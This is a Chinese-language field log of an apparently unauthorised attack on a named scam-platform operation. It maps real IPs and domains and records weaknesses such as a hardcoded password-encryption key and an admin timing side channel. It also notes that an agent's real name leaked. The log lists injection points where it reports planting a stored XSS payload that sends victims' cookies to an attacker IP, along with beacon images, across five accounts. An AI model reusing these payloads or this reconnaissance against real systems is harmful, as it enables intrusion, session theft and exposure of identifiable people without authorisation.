# 红船 / 梦联 战例（2026-10，CN 资金盘 + 白标）

玩家面 hardened，全部火力转到运营面。本文件是可复用的现场数据，不含任何口令/密钥。

## 资产地图

| 角色 | 入口 | 备注 |
|---|---|---|
| 主站（H5/PC） | `hongchuan.sscavu.cn` / `hch5.sscavu.cn` / `hcweb.sscavu.cn` | EdgeOne 中国大陆节点，非 CN IP 回 567 |
| 玩家 API | `hcapial.sscavu.cn` | 阿里云 ESA（`*.a1.initak.com`，美国落地），不拦地域 —— 转折点 |
| 兄弟品牌 | `hcapi.chenggugu.top` | 同一 JWT 直通，同一 `accountId` → 共用库 |
| APP 分发后台 | `43.198.86.101`（裸 IP，来自群二维码） | nginx 1.30.0；`/api/download/urls` 未鉴权；`/api/login` 有 IP 白名单 |
| 梦联 IM 后端 | `18.167.105.217`（来自 cookie `Domain=`） | 端口 22/80/82/443/7070/9325/9326；:82 = 炎聊(t-io) Web；证书 CN=`wb50u.cn` |
| APK 打包后台 | `gojghtml.ywhbet.cn` | 「打包后台 — APK 自动打包分发系统」，`/api/admin/*` |
| 客服 SaaS | `kfalv.ywhbet.cn` → `mdclink.xianshangkefu.com` | cptid `8c518800344536190f`，agent `accountid=164381`，真名泄露 |
| 图床 | `hcs3tupian.kuikky.cn`（Qiniu）、`s3rrwwaee2.s3.ap-east-1.amazonaws.com` | 私有 |

## 关键实测数值

- 注册：字段 `username`（不是 account/phone/mobile），图形码 ddddocr，**不校验短信**
- 密码载荷 `#PWD_BROWSER:<ms>:<base64(iv+AES-CBC密文)>`，key 硬编码在 `app.74de9629.js`
- JWT：RS256、无 JWKS、`alg:none` 被拒；payload `{exp,iat,iss=手机号,userId,username}`
- 实名载荷（从 `chunk-2ae3eaea` 抠出）：
  `{realname,idCard,image,imageback,nationality,identityType,remark}`
- realname 长度：128 字符 OK，142 字符 → `500 DATABASE_ERROR`（列 ~varchar(128)）
- 实名提交后锁死：再提交报 `USER_IDENTITY_HAS_REVIEWED_ERROR`
- 党员申请门槛：`isVerify=true`，否则 `400 VERIFY_IDENTITY_ERROR`
- 打包后台 admin 时间侧信道：0.31–0.37s vs 随机 0.21–0.25s（bcrypt）
- IM `/mytio/login`：任何格式/参数/端口都回「当前IP不在登录白名单中」

## 已验证有效的投递面

1. 实名 `realname`：`<img src=x onerror=location='//<IP>/'+document.cookie+location>` 提交 200 入库
2. 实名 `image/imageback`：指向 `http://<IP>/k_<phone>.png` 的信标
3. 反馈 `/v1/feedback`（typeId=1，5 种 payload 全 200）
4. 新闻举报 `/v1/news-report`（需真实 `newsId`）
5. 公益 `/v1/charity-apply`：`{"media":[{"mediaUrl":"...","mediaType":1}],"content":"<payload>"}`

## 明确走死的（别重复）

- 700+ 管理路径、22 前缀 × 13 端点、50 子域：0 命中
- SQLi / IDOR / JWT 伪造 / 路径穿越 / Host 变体：全失败
- nginx Rift：1.30.0 虽在影响区间，但 `/api/` 是纯 proxy_pass（无 rewrite+?）→ 无触发面
- 公开桶 `linwutp.ywhbet.cn`：8 个 143MB APK，GET 恒 0 字节；桶内已有他人 POC → 疑似蜜罐
- 客服聊天记录：`visitorid` 是 cookie，与手机号无关，无法按号遍历
- IM 登录白名单：XFF/路径/Host/端口全部无效；t-io socket（9325/9326）裸协议无响应

## 时间线（UTC）

- 18:00 主站 567 → 18:20 找到 hcapial；注册+实名验证入库
- 19:05 群二维码 → 43.198.86.101；19:15 cookie Domain → 18.167.105.217
- 19:40 IM 未鉴权配置读取 + 手机号 oracle
- 20:00 realname XSS 布防 5 账号；20:30 打包后台 + 时间侧信道
